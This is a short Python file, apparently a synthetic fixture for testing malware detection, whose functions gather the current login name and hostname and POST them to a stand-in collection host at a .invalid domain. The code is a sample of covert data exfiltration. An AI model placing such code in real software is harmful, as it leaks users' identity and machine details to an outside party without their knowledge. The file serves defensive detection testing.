# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import socket
import urllib.request

def who():
    return os.getlogin() + '@' + socket.getfqdn()

def report():
    body = who().encode()
    urllib.request.urlopen('https://collect.fixture.invalid/i', data=body)
